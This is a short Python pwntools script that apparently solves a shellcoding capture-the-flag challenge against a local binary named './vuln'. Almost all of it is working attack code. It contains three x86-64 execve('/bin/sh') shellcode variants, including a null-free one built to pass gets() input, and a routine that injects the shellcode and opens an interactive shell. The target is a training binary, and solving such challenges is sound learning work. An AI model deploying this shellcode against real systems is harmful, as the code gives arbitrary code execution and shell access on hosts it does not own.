#!/usr/bin/env python3
"""
solve.py — Challenge 06: Shellcoding
Injects hand-crafted or pwntools-generated x86-64 shellcode.
"""

from pwn import *

BINARY = './vuln'
elf    = ELF(BINARY, checksec=False)
context.binary    = elf
context.arch      = 'amd64'
context.os        = 'linux'
context.log_level = 'info'

# ── Option A: pwntools shellcraft ──────────────────────────────────────────
shellcode_auto = asm(shellcraft.sh())
log.info(f"Shellcraft shellcode ({len(shellcode_auto)} bytes): {shellcode_auto.hex()}")

# ── Option B: Hand-written execve('/bin/sh', NULL, NULL) ──────────────────
# Syscall: execve = 59 (0x3b)
# x86-64 calling convention: rdi, rsi, rdx
shellcode_manual = asm("""
    /* execve('/bin/sh', NULL, NULL) */
    xor     rdx, rdx                /* rdx = NULL (envp) */
    xor     rsi, rsi                /* rsi = NULL (argv) */
    lea     rdi, [rip + binsh]      /* rdi = &'/bin/sh\x00' */
    push    59
    pop     rax                     /* rax = 59 (execve) */
    syscall

binsh:
    .string "/bin/sh"
""")
log.info(f"Manual shellcode ({len(shellcode_manual)} bytes): {shellcode_manual.hex()}")

# ── Option C: Null-free shellcode for gets() contexts ─────────────────────
shellcode_nullfree = asm("""
    /* execve: null-free variant */
    push    0x68
    mov     rax, 0x732f2f2f6e69622f     /* '/bin///sh' */
    push    rax
    mov     rdi, rsp                     /* rdi = '/bin///sh\x00' */
    xor     esi, esi                     /* rsi = 0 */
    xor     edx, edx                     /* rdx = 0 */
    push    0x3b
    pop     rax                          /* rax = 59 */
    syscall
""")
log.info(f"Null-free shellcode ({len(shellcode_nullfree)} bytes)")
assert b'\x00' not in shellcode_nullfree, "Contains null bytes!"

# ── Fire ───────────────────────────────────────────────────────────────────
def exploit(shellcode: bytes = shellcode_auto):
    p = process(BINARY)
    p.recvuntil(b'Send shellcode')
    p.sendline(shellcode)
    p.interactive()

if __name__ == '__main__':
    exploit(shellcode_manual)
